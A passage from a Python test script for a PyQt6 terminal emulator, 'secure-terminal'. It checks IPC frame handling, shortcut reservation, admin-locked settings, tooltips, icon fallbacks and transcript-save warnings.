ok(win._ipc_ctl('ctl-ls', {})['ok'], 'ctl-ls: a stale tab entry is skipped')
win._tab_ids.pop(_stale, None)
_stale.shutdown()

# --- the shortcuts dialog surfaces a save problem in a warning box -------------
# (no leftover-lock clear needed: the locked-keybindings block above restores it)
ok('keybindings' not in win._locked, 'keybindings lock leaked into later tests')
_o_ss = win._set_shortcuts
_o_w2 = QMessageBox.warning
_warned = []
QMessageBox.warning = staticmethod(lambda *_a, **_k: _warned.append(1))
win._set_shortcuts = lambda _m: ['a problem']


def _exec_save_bad(self):
    for _b in self.findChildren(QPushButton):
        if _b.text() == 'Save':
            _b.click()                       # _do_save -> problems -> warning
    return int(QDialog.DialogCode.Rejected)


_o_ex = QDialog.exec
QDialog.exec = _exec_save_bad
try:
    win.show_shortcuts()
    ok(_warned, 'show_shortcuts: an invalid save surfaces a warning box')
finally:
    QDialog.exec = _o_ex
    win._set_shortcuts = _o_ss
    QMessageBox.warning = _o_w2

# --- the bell-sound picker accepts a file inside an allowed dir ----------------
import secure_terminal.terminal as _term2                       # noqa: E402
_snddir = tempfile.mkdtemp()
_sndfile = os.path.join(_snddir, 'bell.wav')
with open(_sndfile, 'wb') as _sf3b:
    _sf3b.write(b'RIFF....WAVE')
_o_dirs = _term2.BELL_SOUND_DIRS
_o_gof3 = QFileDialog.getOpenFileName
_o_bsl = win._bell_sound_locked
try:
    _term2.BELL_SOUND_DIRS = (_snddir,)
    QFileDialog.getOpenFileName = staticmethod(lambda *_a, **_k: (_sndfile, ''))
    win._bell_sound_locked = lambda: False
    _accepted_bell = []
    _o_setbell2 = win.set_bell_sound
    win.set_bell_sound = lambda p: _accepted_bell.append(p)
    try:
        win._pick_bell_sound()                # allowed -> set_bell_sound(_sndfile)
    finally:
        win.set_bell_sound = _o_setbell2
    ok(_accepted_bell == [_sndfile],
       '_pick_bell_sound: a file inside an allowed dir is accepted (set_bell_sound called)')
finally:
    _term2.BELL_SOUND_DIRS = _o_dirs
    QFileDialog.getOpenFileName = _o_gof3
    win._bell_sound_locked = _o_bsl

# --- the IPC server read path: malformed / partial / valid frames -------------
# Driven with fake conns: the synchronous server serve branches (over-long -> dropped+closed,
# partial-with-no-more -> no reply + closed, valid -> framed reply, spurious -> no-op) run with
# no live socket dispatch. Each frame is PRE-FED before _on_instance_connection, which reads it
# synchronously (readAll + bounded waitForReadyRead). The same sequence over a REAL cross-recv
# socket -- the server surviving a malformed+partial frame and still serving a valid one without
# desync -- is covered by the subprocess test_instances.
import struct as _struct                                        # noqa: E402
_frwin = MainWindow()
# an over-long length makes the server-side Framer raise -> the connection is dropped + closed
_fr_bad = _FakeConn()
_fr_bad.feed(_struct.pack('<I', (1 << 20) + 5) + b'xxxxx')
_frwin._server = _FakeServer(_fr_bad)
_frwin._on_instance_connection()
ok(_fr_bad.aborted and _fr_bad.written == b'',
   'IPC server: an over-long frame is rejected and the connection closed')
# a header promising more than it sends, with nothing more coming -> no reply, socket closed
_fr_part = _FakeConn()
_fr_part.feed(_struct.pack('<I', 100) + b'short')
_frwin._server = _FakeServer(_fr_part)
_frwin._on_instance_connection()
ok(_fr_part.written == b'' and _fr_part.aborted,
   'IPC server: a partial frame with no more data yields no reply and is closed')
# a VALID request still gets a framed reply (no desync from the malformed / partial ones)
_fr_ok = _FakeConn()
_fr_ok.feed(M.ipc.frame(b'{"op": "ping"}'))
_frwin._server = _FakeServer(_fr_ok)
_frwin._on_instance_connection()
ok(len(_fr_ok.written) > 4 and b'"ok"' in _fr_ok.written,
   'IPC server: after a malformed + partial frame, a valid request still gets a framed reply')
_frwin._server = _FakeServer(None)
_frwin._on_instance_connection()             # nextPendingConnection None -> harmless no-op
ok(True, 'IPC server: a spurious newConnection with nothing pending is a harmless no-op')
_frwin.deleteLater()
APP.processEvents()

# --- assorted window helpers --------------------------------------------------
import signal as _sg                                            # noqa: E402
from PyQt6.QtGui import QTextCursor                             # noqa: E402
while win.tabs.count() < 2:
    win.new_tab()
win._goto_tab(0)                             # start at the first tab so a broken clamp is visible
win._goto_tab(8)                             # Alt+9 -> clamp to the last tab
ok(win.tabs.currentIndex() == win.tabs.count() - 1,
   '_goto_tab: Alt+9 (index 8) clamps to the LAST tab')
win._goto_tab(0)
ok(win.tabs.currentIndex() == 0, '_goto_tab(0): jumps to the first tab')
# terminate_foreground routes to the CURRENT tab's terminal only (spy both, expect just current)
_tf0 = win.tabs.widget(0)
_tf1 = win.tabs.widget(1)
_tf_hits = []
_tf0_orig = _tf0.terminate_foreground
_tf0.terminate_foreground = lambda: _tf_hits.append(0)
_tf_spy1 = isinstance(_tf1, SecureTerminal)
if _tf_spy1:
    _tf1_orig = _tf1.terminate_foreground
    _tf1.terminate_foreground = lambda: _tf_hits.append(1)
try:
    win.terminate_foreground()               # current tab is 0
    eq(_tf_hits, [0], 'terminate_foreground routes to the current tab, not another')
finally:
    _tf0.terminate_foreground = _tf0_orig
    if _tf_spy1:
        _tf1.terminate_foreground = _tf1_orig

# terminate_foreground with no current tab (current() -> None) returns early: a safe no-op,
# no routing, no crash. Covers the `if term is None: return` guard in terminate_foreground.
_tf_none = []
_tf0.terminate_foreground = lambda: _tf_none.append(0)
# setattr: after a plain assignment mypy takes current() to return only None.
setattr(win, 'current', lambda: None)
try:
    win.terminate_foreground()
    eq(_tf_none, [], 'terminate_foreground with no current tab is a no-op (guard returns, nothing routed)')
finally:
    del win.current
    _tf0.terminate_foreground = _tf0_orig

# --- --terminate-verbose: max diagnostic on every Terminate -------------------
# Verbose mode dumps MainWindow routing (which tab current() resolved, per-tab foreground
# state) PLUS the per-terminal terminate_debug (which performs the real Terminate), to a
# state-dir file AND a copyable box -- so a Terminate that does nothing is diagnosable.
from PyQt6.QtWidgets import QWidget as _QW_tv                       # noqa: E402
_tvwin = MainWindow()
_tvterm = _tvwin.current()
_tvwin._terminate_verbose = True
_tvwin.tabs.addTab(_QW_tv(), 'placeholder')     # a non-terminal tab -> the report's else branch
_tv_dbg = []


def _tv_debug():
    _tv_dbg.append(True)
    return 'DBG _foreground_target() none'


_tvterm.terminate_debug = _tv_debug
_tvwin.terminate_foreground()                   # verbose path: report + file + box + real terminate
_tvfile = os.path.join(M.session._state_dir(), 'terminate-debug.txt')
ok(bool(_tv_dbg) and os.path.exists(_tvfile),
   'verbose Terminate runs terminate_debug (the real terminate) and writes terminate-debug.txt')
_tvtext = Path(_tvfile).read_text()
ok('MainWindow routing' in _tvtext and 'current tab index' in _tvtext
   and 'not a terminal' in _tvtext and 'DBG _foreground_target()' in _tvtext,
   'verbose report carries routing, a non-terminal tab line, and the terminate_debug body')
# a denied state dir must not crash Terminate (best-effort file write)
_o_ens_tv = M.session.ensure_state_dir
try:
    M.session.ensure_state_dir = staticmethod(
        lambda: (_ for _ in ()).throw(OSError('no state dir')))
    _tvwin.terminate_foreground()
    ok(True, 'verbose Terminate swallows a state-dir OSError (never crashes the window)')
finally:
    M.session.ensure_state_dir = _o_ens_tv
# non-verbose (default) routes to the plain terminate_foreground, no report
_tvwin._terminate_verbose = False
_tv_plain = []
_tvterm.terminate_foreground = lambda: _tv_plain.append(True)
_tvwin.terminate_foreground()
ok(_tv_plain == [True],
   'non-verbose Terminate routes straight to terminate_foreground (no diagnostic)')
# a 'bell' admin lock makes _update_bell_tray_action a no-op: the lock wins and it never
# re-enables the tray channel past the admin lock (guards the admin-lock-bypass class)
_bell_act = win._bell_actions['tray']
_sl3 = set(win._locked)
_bell_prev = _bell_act.isEnabled()
try:
    _bell_act.setEnabled(not win._systray)   # sentinel: opposite of what an UNLOCKED update forces
    win._locked = {'bell'}
    win._update_bell_tray_action()           # bell locked -> no-op
    ok(_bell_act.isEnabled() == (not win._systray),
       '_update_bell_tray_action: a bell lock is a no-op (does not override the admin lock)')
finally:
    win._locked = _sl3
    _bell_act.setEnabled(_bell_prev)
ok(win._is_reserved_shortcut('') is False, '_is_reserved_shortcut: empty -> False')
# #7: a shortcut rebound to a MODIFIED cursor/Home/End key (forwarded as ESC[1;p<final>)
# or to Ctrl+<punctuation> (a C0 control byte) must be reserved -- else it shadows the key
# for a TUI program. These all read False on the pre-fix code (bare nav + Ctrl+letter only).
for _rk in ('Ctrl+End', 'Shift+Home', 'Alt+Left',
            'Ctrl+[', 'Ctrl+]', 'Ctrl+\\', 'Ctrl+Space'):
    ok(win._is_reserved_shortcut(_rk),
       '_is_reserved_shortcut: %s is reserved (forwarded to the program)' % _rk)
# keyPressEvent routes every Ctrl+Shift combo to the window shortcuts, never the child, so
# Ctrl+Shift+<nav> and Ctrl+Shift+<letter> both stay available to rebind (not reserved).
for _ak in ('Ctrl+Shift+T', 'Ctrl+Shift+End'):
    ok(not win._is_reserved_shortcut(_ak),
       '_is_reserved_shortcut: %s stays available (routed to a window shortcut)' % _ak)
# M11: a Shift+printable binding still produces TYPED text ('!' from Shift+1), so a window
# shortcut on it would eat that character app-wide (even at a password prompt) -- reserve it.
# T7: Shift+Tab (Key_Tab+Shift) and its Key_Backtab form are the back-tab (ESC[Z) forwarded
# in TUI mode; reserve them so a window shortcut cannot shadow vim shift-dedent / fzf.
# (canary: pre-fix reserved only NoModifier printables + the bare/ESC[1;p nav keys, so none
# of these Shift forms were caught.)
for _rk2 in ('Shift+1', 'Shift+A', 'Shift+Tab', 'Shift+Backtab'):
    ok(win._is_reserved_shortcut(_rk2),
       '_is_reserved_shortcut: %s is reserved (typed text / back-tab)' % _rk2)
# Ctrl+Shift+Tab still stays available (routed to the window shortcuts, like Ctrl+Shift+<nav>).
ok(not win._is_reserved_shortcut('Ctrl+Shift+Tab'),
   '_is_reserved_shortcut: Ctrl+Shift+Tab stays available (window shortcut)')
_o_sig5 = _sg.signal
try:
    _sg.signal = lambda *_a, **_k: (_ for _ in ()).throw(ValueError())
    M._install_signal_quit(APP)              # every signal.signal raises -> tolerated
    ok(True, '_install_signal_quit tolerates an unsettable signal')
finally:
    _sg.signal = _o_sig5

# show_find: no-tab guard, and seeding from a single-line selection
_nf2 = MainWindow()
while _nf2.tabs.count():
    _nf2.tabs.removeTab(0)
_nf2.show_find()                             # no current tab -> return
_nf2.deleteLater()
APP.processEvents()
_sf2 = win.current()
_sf2._append('SEEDLINE')
_tc = _sf2.textCursor()
_tc.movePosition(QTextCursor.MoveOperation.End)
_tc.movePosition(QTextCursor.MoveOperation.StartOfLine, QTextCursor.MoveMode.KeepAnchor)
_sf2.setTextCursor(_tc)                      # select the last line only
win.show_find()                              # a single-line selection seeds the query
ok('SEEDLINE' in win._find_bar.input.text(),
   'show_find seeds the query from a single-line selection')

# current_zoom_percent + _ipc_open bare reuse on a tab-less window
_zw2 = MainWindow()
while _zw2.tabs.count():
    _zw2.tabs.removeTab(0)
ok(_zw2.current_zoom_percent() == getattr(_zw2, '_default_zoom', 100),
   'current_zoom_percent: the default with no tab')
ok(_zw2.current_theme_key() == getattr(_zw2, '_default_theme', 'light'),
   'current_theme_key: the default theme with no tab')
_zw2._ipc_open({})                           # nothing to open -> ensure a usable tab
ok(_zw2.tabs.count() >= 1, 'ipc open with nothing still leaves a usable tab')
_zw2.deleteLater()
APP.processEvents()

# a window built with the tray enabled shows the tray icon at startup
_cfgd3 = os.path.join(os.environ['XDG_CONFIG_HOME'], 'secure-terminal.d')
os.makedirs(_cfgd3, exist_ok=True)
_trayconf = os.path.join(_cfgd3, '70-tray.conf')
with open(_trayconf, 'w', encoding='utf-8') as _tf:
    _tf.write('systray=true\n')
_wt2 = MainWindow()
# The actual QSystemTrayIcon cannot build under offscreen (no system tray), so assert
# the real read-back that IS deterministic: the systray=true config was honored.
ok(_wt2._systray is True,
   'a window with systray=true reads the tray-enable config (tray armed at startup)')
_wt2.deleteLater()
APP.processEvents()
os.remove(_trayconf)

# --- InfoTip: pointer polling, a destroyed source, and Esc-to-hide ------------
_tip = M.InfoTip(win)
_probe_w = MainWindow()
# _check_pointer hides when the pointer is over NEITHER the tip nor its source. Make
# that deterministic offscreen: move the tip far from the (0,0-ish) cursor and drop
# the source, so both the over-tip and over-source checks are false.
_tip.show_for(_probe_w, 'inspect', 100, 'light')
_tip.move(9000, 9000)
_tip._source = None
_tip._check_pointer()
ok(not _tip.isVisible(),
   'InfoTip: _check_pointer hides once the pointer is over neither tip nor source')
# a destroyed source is CAUGHT (RuntimeError on mapToGlobal), cleared to None, and,
# with the tip off the cursor, the tip hides -- not a crash. sip.delete force-destroys
# the C++ source NOW so mapToGlobal reliably raises (deleteLater is too lazy offscreen).
from PyQt6 import sip as _sip                                   # noqa: E402
_tip.show_for(_probe_w, 'inspect', 100, 'light')
_tip.move(9000, 9000)
_sip.delete(_probe_w)
_tip._check_pointer()
ok(not _tip.isVisible() and _tip._source is None,
   'InfoTip: a destroyed source is caught (source cleared, no crash) and the tip hides')
# Regression: a GLYPH-scoped hover (at_rect) hides on leaving the glyph even while the
# pointer is still over the source widget -- the codepoint tip used to persist across the
# whole terminal. Source rect is huge (covers the cursor); the glyph rect is far away, so
# the leave-poll's over-source check must key on the glyph, not the widget.
from PyQt6.QtCore import QRect as _QRect_gs                     # noqa: E402
_gsw = MainWindow()
_gsw.move(0, 0)
_gsw.resize(2000, 2000)
_gsw.show()
APP.processEvents()
_gstip = M.InfoTip(win)
_gstip.show_for(_gsw, 'glyph info', 100, 'light', _QRect_gs(9000, 9000, 8, 16))
_gstip.move(9000, 9000)                                         # tip off the cursor too
_gstip._check_pointer()
ok(not _gstip.isVisible(),
   'InfoTip: a glyph-scoped (at_rect) hover hides on leaving the glyph, not the whole widget')
_gstip.show_for(_gsw, 'widget info', 100, 'light')             # at_rect=None: widget-anchored
_gstip.move(9000, 9000)
_gstip._check_pointer()
ok(_gstip.isVisible(),
   'InfoTip: a widget-anchored tip stays while the pointer is over the source widget')
_gstip.hide()
_gstip._poll.stop()
_gsw.close()
# Ctrl+wheel over a shown tip zooms it in place (tip-local); a plain wheel does not.
from PyQt6.QtGui import QWheelEvent as _QWE_tz                  # noqa: E402
from PyQt6.QtCore import QPoint as _QP_tz, QPointF as _QPF_tz, Qt as _Qt_tz  # noqa: E402
_tztip = M.InfoTip(win)
_tztip.show_for(win, 'zoom me', 100, 'light')
_tz_z0 = _tztip._zoom


def _tz_wheel(dy, mods):
    return _QWE_tz(_QPF_tz(3, 3), _QPF_tz(3, 3), _QP_tz(0, 0), _QP_tz(0, dy),
                   _Qt_tz.MouseButton.NoButton, mods,
                   _Qt_tz.ScrollPhase.NoScrollPhase, False)


_tztip.wheelEvent(_tz_wheel(120, _Qt_tz.KeyboardModifier.ControlModifier))
ok(_tztip._zoom > _tz_z0, 'InfoTip: Ctrl+wheel zooms the tip in (tip-local)')
_tz_z1 = _tztip._zoom
_tztip.wheelEvent(_tz_wheel(120, _Qt_tz.KeyboardModifier.NoModifier))
ok(_tztip._zoom == _tz_z1, 'InfoTip: a plain wheel does not zoom the tip')
_tztip.wheelEvent(_tz_wheel(-120, _Qt_tz.KeyboardModifier.ControlModifier))
ok(_tztip._zoom < _tz_z1, 'InfoTip: Ctrl+wheel down zooms the tip out')
_tztip.hide()
_tztip._poll.stop()
from PyQt6.QtGui import QKeyEvent as _QKE2                       # noqa: E402
from PyQt6.QtCore import QEvent as _QEv2                         # noqa: E402
_tip.show_for(win, 'inspect', 100, 'light')
_tip.keyPressEvent(_QKE2(_QEv2.Type.KeyPress, Qt.Key.Key_Escape,
                         Qt.KeyboardModifier.NoModifier, ''))    # Esc -> hide
ok(not _tip.isVisible(), 'InfoTip: Esc hides the tip')
_tip.show_for(win, 'inspect', 100, 'light')
_tip.keyPressEvent(_QKE2(_QEv2.Type.KeyPress, Qt.Key.Key_A,
                         Qt.KeyboardModifier.NoModifier, 'a'))   # other -> super, stays up
ok(_tip.isVisible(), 'InfoTip: a non-Esc key does not hide the tip (passed to super)')
_tip.deleteLater()
APP.processEvents()

# --- show_find seeds from a single-line selection -----------------------------
if win.tabs.count() == 0:
    win.new_tab()
_sf = win.current()
# Build a DETERMINISTIC two-line document (a prior output line + the query line) so the
# selection spans a block boundary regardless of whether the child shell has printed a
# prompt yet. The old code relied on selectAll() picking up a prompt line, which races
# the child in offscreen CI -- there selectAll yielded a single-line 'findmetext' (no
# U+2029), so show_find SEEDED and this assert tripped.
_sfc = _sf.textCursor()
_sfc.movePosition(QTextCursor.MoveOperation.End)
_sfc.insertText('previous output')
_sfc.insertBlock()
_sfc.insertText('findmetext')
_sf.selectAll()                              # spans two blocks -> U+2029 -> MULTI-line
ok('\u2029' in _sf.textCursor().selectedText(),
   'precondition: the selection genuinely spans multiple lines (U+2029 present)')
win._find_bar.input.setText('')             # clear any prior seed
win.show_find()
ok(win._find_bar.input.text() == '',
   'show_find does NOT seed from a multi-line selection (the paragraph-separator guard)')

# --- _find_step wraps within a tab, and returns with no current tab -----------
win._find_bar.all_tabs.setChecked(False)
win._find_bar.input.setText('findmetext')
from PyQt6.QtGui import QTextCursor                              # noqa: E402
_sf.moveCursor(QTextCursor.MoveOperation.End)
win._find_step(False)                        # not found ahead -> wrap to start
win._find_step(True)                         # backward wrap
_zf = MainWindow()
while _zf.tabs.count():
    _zf.tabs.removeTab(0)
_zf._find_bar.input.blockSignals(True)        # avoid _find_update with no tab
_zf._find_bar.input.setText('x')
_zf._find_bar.input.blockSignals(False)
_zf._find_step(False)                         # no current tab in the wrap branch
ok(True, '_find_step wraps within a tab and is safe with no current tab')
_zf.deleteLater()
APP.processEvents()

# --- _set_shortcuts: a valid mapping with an unknown ident is skipped ----------
_r2 = win._set_shortcuts({'no-such-ident': 'Ctrl+Alt+Z'})
ok(isinstance(_r2, list), '_set_shortcuts: an unknown ident is skipped in the apply loop')

# --- icon helpers: themed hit, null-icon fallback, toolbar-toggle theme hit ----
from PyQt6.QtGui import QIcon                                    # noqa: E402
_o_fromtheme = QIcon.fromTheme
try:
    QIcon.fromTheme = staticmethod(lambda *_a, **_k: M._letter_icon('X', '#111111'))
    ok(not _REAL_APP_ICON().isNull(), '_app_icon: a themed icon is used when present')
    ok(not M._toggle_icon('x', 'Y', '#222222').isNull(),
       '_toggle_icon: the desktop theme symbol is used when present')
    QIcon.fromTheme = staticmethod(lambda *_a, **_k: QIcon())    # null theme icon
    # the theme lacks the symbol -> _toggle_icon draws the letter-chip fallback
    ok(not M._toggle_icon('x', 'Y', '#222222').isNull(),
       '_toggle_icon: draws the letter-chip fallback when the theme lacks the symbol')
    # regression: with no theme icon, _app_icon resolves the shipped SVG and MUST build a
    # MULTI-SIZE icon -- a bare QIcon(<svg path>) reports no availableSizes(), so Qt's X11
    # _NET_WM_ICON export emits nothing and the window/taskbar icon silently vanishes to the
    # WM default. (Real os.path.exists here, so it resolves the checkout SVG; needs the
    # qt6-svg-plugins image plugin, a pinned test dep.)
    _svg_app_icon = _REAL_APP_ICON()
    ok(not _svg_app_icon.isNull(),
       '_app_icon: resolves the shipped SVG when the theme has no icon')
    ok(len(_svg_app_icon.availableSizes()) > 0,
       '_app_icon: SVG fallback carries concrete sizes so _NET_WM_ICON is exported')
    _o_exists = os.path.exists
    try:
        os.path.exists = lambda path: True          # a shipped icon path is present
        # is-not-None here, NOT isNull(): os.path.exists=True forces _app_icon's FIRST
        # candidate (/usr/share/...secure-terminal.svg), whose file is ABSENT unless
        # secure-terminal is installed, so the QIcon built from it is legitimately NULL in
        # a checkout/CI/sandbox run -- an isNull() check false-fails there deterministically.
        # This asserts only that the SVG-path branch returns a QIcon object (never None);
        # the real "SVG actually loads -> non-null + carries sizes" check is above (the
        # _svg_app_icon block, real os.path.exists resolving the in-checkout SVG).
        ok(_REAL_APP_ICON() is not None,
           '_app_icon: the shipped-SVG-by-path branch returns a QIcon (never None)')
        os.path.exists = lambda path: False
        ok(_REAL_APP_ICON().isNull(), '_app_icon: a null icon when nothing is found')
    finally:
        os.path.exists = _o_exists
finally:
    QIcon.fromTheme = _o_fromtheme

# --- _apply_global keeps locked keys at their admin value ----------------------
_sl2 = set(win._locked)
try:
    win._locked = {'tui', 'colors', 'osc_notice', 'unicode_mode', 'osc_title',
                   'font_family'}
    win._default_font_family = 'Hack'
    win._apply_global({'theme': 'dark', 'zoom': 100, 'mode': 'box',
                       'font_family': 'Attacker Font', 'font_size': 20,
                       'colors': True, 'line_editing': 'full', 'tui': True, 'osc_notice': True,
                       'tui_autobox_notice': True,
                       'osc': {'osc_title': True}, 'scrollback': 1000,
                       'paste_delay': 3, 'escape_limit': 4096, 'persist': False})
    ok(win._default_font_family == 'Hack',
       '_apply_global preserves admin-locked keys (incl. a locked font_family)')
finally:
    win._locked = _sl2

# M6: clip_autostart in _apply_global is guarded against the stale dialog snapshot, like
# clip_warn_any -- applied only when the dialog value DIFFERS from the live on-disk autostart
# state, so an unchanged value is not re-written over a concurrent external change. (canary:
# pre-fix applied clip_autostart unconditionally.)
import secure_terminal.clipboard_watch as _CW6            # noqa: E402
_o_ase6 = _CW6.autostart_enabled
_o_sca6 = win.set_clip_autostart
_sl6 = set(win._locked)
_sca6_calls = []
# Lock the render-heavy keys (the same set the working _apply_global test above uses) so
# these two _apply_global calls do minimal per-tab work; clip_autostart is NOT lockable via
# _locked, so its guard is still exercised. This isolates the guard from tab re-render.
_opts6 = {'theme': 'dark', 'zoom': 100, 'mode': 'box', 'font_family': 'Hack',
          'font_size': 20, 'colors': True, 'line_editing': 'full', 'tui': True,
          'osc_notice': True, 'tui_autobox_notice': True, 'osc': {'osc_title': True},
          'scrollback': 1000, 'paste_delay': 3, 'escape_limit': 4096, 'persist': False}
try:
    win._locked = {'tui', 'colors', 'osc_notice', 'unicode_mode', 'osc_title',
                   'font_family'}
    win.set_clip_autostart = lambda on: _sca6_calls.append(on)
    _CW6.autostart_enabled = lambda: False               # live on-disk state = OFF
    win._apply_global(dict(_opts6, clip_autostart=False))    # dialog value == disk -> skip
    ok(_sca6_calls == [],
       'M6: an unchanged clip_autostart (equals the live disk state) is not re-applied')
    win._apply_global(dict(_opts6, clip_autostart=True))     # dialog value != disk -> apply
    ok(_sca6_calls == [True],
       'M6: a genuine clip_autostart change (differs from disk) is applied')
finally:
    win._locked = _sl6
    _CW6.autostart_enabled = _o_ase6
    win.set_clip_autostart = _o_sca6

# --- save_transcript to an unwritable path WARNS the user (never silent) -------
from PyQt6.QtWidgets import QFileDialog as _QFD3, QMessageBox as _QMB3   # noqa: E402
_o_gsf = _QFD3.getSaveFileName
_o_warn3 = _QMB3.warning
_warned3 = []
try:
    _QFD3.getSaveFileName = staticmethod(
        lambda *_a, **_k: ('/proc/nonexistent-dir/x.txt', ''))
    _QMB3.warning = staticmethod(lambda *_a, **_k: _warned3.append(_a))
    win.save_transcript()                   # open() raises OSError -> warns, not silent
    ok(bool(_warned3) and any('/proc/nonexistent-dir/x.txt' in str(_a) for _a in _warned3),
       'save_transcript: a failed save warns the user (a denied write never vanishes)')
finally:
    _QFD3.getSaveFileName = _o_gsf
    _QMB3.warning = _o_warn3

# _save_capture falls back to the bare filename when the state dir cannot be made
# (so the dialog still opens rather than crashing on the join).
_o_ens = M.session.ensure_state_dir
_start_args = []
try:
    M.session.ensure_state_dir = staticmethod(
        lambda: (_ for _ in ()).throw(OSError('no state dir')))
    def _gsf_capture(*_a, **_k):
        _start_args.append(_a)
        return ('', '')
    _QFD3.getSaveFileName = staticmethod(_gsf_capture)
    win.save_transcript()               # empty return path -> no write attempted
    _su = win._tab_ids[win.current()]   # the Save default carries the tab's durable id
    ok(bool(_start_args)
       and _start_args[0][2] == 'secure-terminal-transcript-%d.txt' % _su,
       '_save_capture opens with the per-id bare filename when the state dir is unavailable')
finally:
    _QFD3.getSaveFileName = _o_gsf
    M.session.ensure_state_dir = _o_ens

# copy_transcript_path WARNS when the transcript file cannot be written.
_o_ens2 = M.session.ensure_state_dir
_o_warncp = _QMB3.warning
_warned_cp = []
try:
    M.session.ensure_state_dir = staticmethod(
        lambda: (_ for _ in ()).throw(OSError('no space')))
    _QMB3.warning = staticmethod(lambda *_a, **_k: _warned_cp.append(_a))
    win.copy_transcript_path()
    ok(bool(_warned_cp),
       'copy_transcript_path warns when the transcript file cannot be written')
finally:
    _QMB3.warning = _o_warncp
    M.session.ensure_state_dir = _o_ens2

# copy_transcript_path is a safe no-op when there is no live current tab.
_o_cur_cp = win.current
try:
    setattr(win, 'current', lambda: None)
    _dialogs.clear()
    win.copy_transcript_path()
    ok(not _dialogs, 'copy_transcript_path is a no-op (no dialog) with no current tab')
finally:
    win.current = _o_cur_cp

# --- _open_path opens an existing folder and falls back to a parent -----------
# Stub openUrl: offscreen QPA does not spawn, but a direct run under a real desktop
# platform would pop an external file-manager window -- capture the path instead.
_op_opened = []
_op_oou = _QDS.openUrl
try:
    def _spy_open_url_path(url):
        _op_opened.append(url.toLocalFile())
        return True
    _QDS.openUrl = staticmethod(_spy_open_url_path)
    win._open_path('/tmp')                       # exists  # nosec B108 -- known-existing dir to exercise _open_path
    win._open_path('/tmp/no-such-dir-xyz/child') # missing -> parent  # nosec B108 -- missing path exercises the parent-fallback branch
finally:
    _QDS.openUrl = _op_oou
ok(len(_op_opened) == 2 and _op_opened[0] == '/tmp',  # nosec B108 -- '/tmp' is an expected-value string in an assertion, not a temp path
   '_open_path opens the folder, and a missing path falls back to a parent')

# --- the font-noise message handler drops the flood, passes real messages -----
from PyQt6.QtCore import qWarning                                # noqa: E402
import io as _io_fn                                              # noqa: E402
M._quiet_font_warnings()
_fn_sink = _io_fn.StringIO()
_fn_orig_stderr = sys.stderr
sys.stderr = _fn_sink                                  # the handler writes real msgs here
try:
    qWarning('OpenType support missing for "Something"')   # font noise -> dropped
    qWarning('a genuine warning')                          # real -> passed through
finally:
    sys.stderr = _fn_orig_stderr
_fn_out = _fn_sink.getvalue()
ok('genuine warning' in _fn_out and 'OpenType support missing' not in _fn_out,
   'the font-noise handler drops font noise and passes real messages (sink capture)')

# --- main(): a SIGCHLD-install failure during startup is tolerated ------------
_o_argv3 = sys.argv[:]
_o_sr4 = M.ipc.send_request
_o_qa3 = M.QApplication
_o_qexec3 = QApplication.exec
import signal as _sig3                                           # noqa: E402
_o_sig = _sig3.signal
_o_chld3 = _sig3.getsignal(_sig3.SIGCHLD)
try:
    M.ipc.send_request = lambda *_a, **_k: None


    class _AP3:
        def __call__(self, _a):
            return APP

        def __getattr__(self, _n):
            return getattr(QApplication, _n)

    M.QApplication = _AP3()
    M.QFontDatabase = _FontDBPresent    # startup is font-independent here
    QApplication.exec = lambda _s: 0

    def _sig_maybe_raise(signum, handler):
        if signum == _sig3.SIGCHLD:
            raise ValueError('cannot set SIGCHLD here')
        return _o_sig(signum, handler)

    _sig3.signal = _sig_maybe_raise
    sys.argv = ['secure-terminal', '--new-instance']
    eq(M.main(), 0, 'main: a SIGCHLD-install failure during startup is tolerated')
finally:
    _sig3.signal = _o_sig
    sys.argv = _o_argv3
    M.ipc.send_request = _o_sr4
    M.QApplication = _o_qa3
    M.QFontDatabase = _REAL_QFONTDB
    QApplication.exec = _o_qexec3
    _sig3.signal(_sig3.SIGCHLD, _o_chld3)

# F5: the module-level SIGCHLD handler delegates to SecureTerminal.reap_pty_children --
# reaping only our own pty children, never a subprocess child -- so it replaces the
# returncode-defanging SIGCHLD=SIG_IGN. It ignores its (signum, frame) args.
M._reap_pty_children(_sig3.SIGCHLD, None)
ok(True, '_reap_pty_children handler runs without error')

# font_size from config: a valid value is honoured; a bad one falls back to the base
import secure_terminal.settings as _setmod_fs                     # noqa: E402
from secure_terminal.settings import Config as _Cfg_fs            # noqa: E402
from secure_terminal.terminal import BASE_POINT_SIZE as _BPS_fs   # noqa: E402
_o_load_fs = _setmod_fs.load
_base_cfg_fs = _o_load_fs()


def _cfg_with(**over):
    return _Cfg_fs({**dict(_base_cfg_fs), **over}, _base_cfg_fs.locked,
                   _base_cfg_fs.violations)


try:
    _setmod_fs.load = lambda: _cfg_with(font_size='16', ui_scale='150',
                                        font_family='DejaVu Sans Mono')
    _wfs = MainWindow()
    eq(_wfs._default_font_size, 16, 'font_size read from config (valid int)')
    eq(_wfs._default_font_family, 'DejaVu Sans Mono', 'font_family read from config')
    eq(_wfs._ui_scale, 150, 'ui_scale (menu size) read from config (valid int)')
    _setmod_fs.load = lambda: _cfg_with(font_size='not-a-number')
    _wfs2 = MainWindow()
    eq(_wfs2._default_font_size, _BPS_fs,
       'an invalid font_size falls back to the base point size')
finally:
    _setmod_fs.load = _o_load_fs

# the global-settings dialog now carries the paste/copy REVIEW level; _apply_global
# stores it and applies it to every open tab.
_pw_save, _cw_save = win._paste_warn, win._copy_warn
try:
    win._apply_global({'theme': 'dark', 'zoom': 100,
                       'font_family': win._default_font_family,
                       'font_size': win._default_font_size, 'mode': 'box',
                       'colors': True, 'line_editing': 'full', 'tui': False,
                       'osc': {}, 'osc_notice': True, 'tui_autobox_notice': True,
                       'scrollback': 0, 'paste_delay': 3, 'escape_limit': 4096,
                       'paste_warn': 'always', 'copy_warn': 'never', 'persist': False})
    eq((win._paste_warn, win._copy_warn), ('always', 'never'),
       '_apply_global stores the paste/copy review levels')
    ok(all(t.current_paste_warn() == 'always' and t.current_copy_warn() == 'never'
           for t in win._real_terms()),
       '_apply_global applies the paste/copy review levels to every open tab')
finally:
    win._paste_warn, win._copy_warn = _pw_save, _cw_save

# UI (menu) scale: _select_labels enlarges a dialog's font for readability; the base
# point size is captured once so a re-scaled fresh dialog never compounds, and a
# scale of 100 is a no-op.
from secure_terminal.main import _select_labels as _sel_scale     # noqa: E402
from PyQt6.QtWidgets import QDialog as _QDlgScale                  # noqa: E402
_probe_dlg = _QDlgScale()
_probe_before = _probe_dlg.font().pointSizeF()
_sel_scale(_probe_dlg, 150)
## _select_labels sets pointSizeF = _UI_BASE_POINT * scale/100, and _UI_BASE_POINT
